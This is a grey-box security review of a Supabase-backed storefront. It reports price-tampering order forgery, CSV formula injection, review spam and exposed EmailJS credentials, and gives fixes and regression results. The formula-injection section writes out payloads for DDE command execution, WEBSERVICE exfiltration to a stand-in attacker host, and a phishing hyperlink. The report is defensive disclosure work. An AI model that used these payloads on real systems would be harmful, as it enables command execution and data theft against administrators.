# Security Review — Nana Herbiotics Storefront

**Target:** `nana-herbiotics-client` — a React + Vite single-page storefront backed by Supabase (Postgres + PostgREST + GoTrue auth), deployed on Vercel. Cash-on-Delivery e-commerce with a public catalogue, customer reviews, a checkout that records orders, and a Google-authenticated admin dashboard.

**Author:** Saif Ullah · **Review type:** grey-box (source + live testing) · **Date:** December 2026

> All live testing was performed against a disposable, seeded Supabase project created
> specifically for this review. No real customer data was accessed or modified, and the
> attacker role used **only the public `anon` key** that already ships in the site's
> JavaScript bundle — i.e. the capability of any anonymous visitor.

---

## 1. Executive summary

The application's **authorization model is sound** — the admin boundary is enforced in the
database (`is_admin()` in Row-Level Security), not just in the UI, so an attacker cannot read
other customers' orders or act as admin. That is a genuine strength and rules out the most
common Supabase mistake.

The weaknesses are in **input trust**: the checkout let the *browser* decide how much an order
costs, and admin-facing exports treated attacker-supplied text as spreadsheet formulas.

| ID | Title | Severity | Status |
|----|-------|----------|--------|
| **V1** | Price tampering & order forgery (client-controlled totals) | **High** | **Fixed** |
| **V2** | Spreadsheet (CSV) formula injection in order export | **Medium** | **Fixed** |
| **V3** | Review spam / abuse (unauthenticated instant publish, no throttle) | **Medium** | Recommended |
| **V4** | EmailJS credential exposure / email abuse | **Medium** | Recommended |

**Not vulnerable (verified):** no SQL injection (PostgREST parameterises), no stored/reflected
XSS (React escapes all rendered values; no `dangerouslySetInnerHTML`), no admin-privilege
bypass (DB-enforced), and secrets (`.env`, `service_role` key) are correctly git-ignored and
never committed.

---

## 2. Scope & methodology

- **Source review** of `src/` (stores, lib, components) and `supabase/*.sql` (schema + RLS).
- **Data-flow analysis** of the three trust boundaries: anonymous visitor → DB, admin → DB,
  and DB data → admin's local machine (the Excel export).
- **Live exploitation** against a throwaway Supabase project seeded with the real schema
  (`reviews.sql` + `admin-schema.sql`) and fake data, using only the `anon` key.
- **Fix + regression**: patches applied, then the same exploits re-run to confirm closure.

PoC scripts: `security/` (parameterised by `SUPABASE_URL` / `SUPABASE_ANON_KEY` env vars).

---

## 3. Findings

### V1 — Price tampering & order forgery  ·  High  ·  Fixed

**Root cause.** Checkout wrote orders straight from the browser with the `anon` key, and the
RLS policy was permissive:

```sql
-- supabase/admin-schema.sql (original)
create policy "place order" on public.orders
  for insert to anon, authenticated
  with check (true);          -- accepts ANY row the client sends
```

The client computed every monetary field and sent it verbatim
(`src/components/CartDrawer.tsx` → `src/store/orders.ts`):

```ts
subtotal,                       // from the browser
delivery,                       // from the browser
total: subtotal + delivery,     // from the browser
products: [{ name, size, qty, price }]  // prices from the browser
```

Nothing server-side recomputed or validated these, so an anonymous attacker could record a
real cart for **any price**, submit physically impossible orders, and flood the table and the
admin's email with forged orders (no authentication, no rate limit).

**Evidence (live, anon key only).**

```
V1a  tampered order: Rs 13,500 of goods recorded as total = Rs 1   -> HTTP 201 STORED
V1b  negative total (Rs -9999)                                     -> HTTP 201 ACCEPTED
     zero total on real goods                                      -> HTTP 201 ACCEPTED
     total != subtotal + delivery (total = Rs 999,999)             -> HTTP 201 ACCEPTED
V1c  15 / 15 forged orders accepted in ~370 ms from one client
control: GET /orders as anon -> 0 rows  (admin-only read holds — a good control)
```

**Impact.** Financial loss on COD fulfilment (goods shipped for Rs 1), corrupted order/revenue
records, and operational denial-of-service through order/email flooding.

**Fix (applied).** The browser may no longer insert orders. A `SECURITY DEFINER` function,
`place_order(p_items, p_customer)`, looks up authoritative prices server-side, recomputes
`subtotal / delivery / total`, validates product ids and quantities, applies a coarse
per-phone throttle, and inserts the order itself. Direct `INSERT` on `orders` is revoked from
`anon`/`authenticated`; the client now sends only `{id, qty}` + contact details. Non-negative
CHECK constraints added as defense-in-depth. See `supabase/security-fixes.sql`,
`src/store/orders.ts`, `src/components/CartDrawer.tsx`.

**Regression (live, after fix).**

```
direct tampered POST /orders (total = Rs 1)      -> HTTP 401  permission denied (insert revoked)
place_order() with smuggled total = 1            -> server returned total = Rs 15,990 (client value discarded)
unknown product id                               -> HTTP 400  "unknown product"
quantity 9999                                     -> HTTP 400  "invalid quantity"
flood: 6 orders / same phone / 10 min            -> 5 accepted, 1 throttled
```

---

### V2 — Spreadsheet (CSV) formula injection in order export  ·  Medium  ·  Fixed

**Root cause.** Order fields are filled by anonymous visitors (via V1, or legitimately), and
`src/lib/export-orders.ts` fed them straight into `XLSX.utils.json_to_sheet` with no
neutralisation of the formula-trigger characters `= + - @`.

**Evidence.** An order placed with
`customer_name = =cmd|'/C calc.exe'!A1`,
`customer_email = =WEBSERVICE("http://attacker…"&…)`,
`address = =HYPERLINK("https://evil…","Verify")`
produced an export whose 3/3 attacker cells were written **unsanitised**, starting with `=`.

**Honest scope of impact.** These are stored as *string* cells, so **modern Excel opening the
`.xlsx` shows them as literal text** — it does not auto-execute them. The payloads *do*
evaluate when the data is opened/imported as **CSV**, in **Google Sheets**, or in
**LibreOffice**, or if the admin pastes a cell into a formula context — enabling
`=WEBSERVICE()` data exfiltration, DDE command execution, or a disguised phishing hyperlink,
all in the admin's security context. This is CWE-1236 (Formula Injection); exploitation is
conditional on the consuming program, hence **Medium**, not High.

**Fix (applied).** `safeCell()` prefixes any value beginning with `= + - @` (or whitespace/tab)
with a single quote, forcing it to be read as literal text everywhere. Numbers are untouched.
Re-running the export over the same payloads: **0/3** cells are now formulas.

---

### V3 — Review spam / abuse  ·  Medium  ·  Recommended

**Root cause.** `reviews` allows anonymous `INSERT` with instant publish
(`with check (approved = true)`), no rate limit and no moderation
(`supabase/reviews.sql`, `auto-publish.sql`). Anyone can publish unlimited reviews under any
name on any product — spam, defamation, SEO abuse, or rating manipulation.

**Recommended fix (choose one):**
- **Moderation:** `alter column approved set default false`, and show only approved reviews
  (the admin already has a delete/approve path). Lowest effort, highest assurance.
- **Keep instant publish but gate it:** route submission through a `submit_review()`
  `SECURITY DEFINER` function (same pattern as `place_order`) that enforces a per-IP/per-name
  throttle, and add a CAPTCHA (Cloudflare Turnstile / hCaptcha) to the review form.

---

### V4 — EmailJS credential exposure / email abuse  ·  Medium  ·  Recommended

**Root cause.** `VITE_EMAILJS_SERVICE_ID`, template ids and `VITE_EMAILJS_PUBLIC_KEY` ship in
the client bundle (`src/lib/email.ts`), and the customer template's recipient is the
parameter `to_email`. Anyone can lift these from the bundle and call `emailjs.send(...)` to
send **Nana-Herbiotics-branded email to arbitrary recipients** (phishing) or exhaust the
sending quota.

**Recommended fix:**
- Move email sending server-side (a Supabase Edge Function or the `place_order` path calling a
  mail API with a *secret* key), so no sending credential reaches the browser; **or**
- In EmailJS, enable the **private key / "block headless" strict mode** and lock the
  **allowed origins** to the production domain. This reduces but does not eliminate abuse —
  server-side sending is the robust fix.

---

## 4. Remediation summary

| ID | Fix | Where |
|----|-----|-------|
| V1 | `place_order` SECURITY DEFINER RPC + revoke anon INSERT + CHECK constraints + client sends id/qty only | `supabase/security-fixes.sql`, `src/store/orders.ts`, `src/components/CartDrawer.tsx` |
| V2 | `safeCell()` neutralises `= + - @` before export | `src/lib/export-orders.ts` |
| V3 | Re-enable moderation **or** gated `submit_review()` + CAPTCHA | recommended |
| V4 | Server-side email **or** EmailJS strict mode + origin allow-list | recommended |

**Verification:** `tsc --noEmit` passes; V1 and V2 exploits re-run after patching and are
blocked (section 3). PoCs are in `security/`.
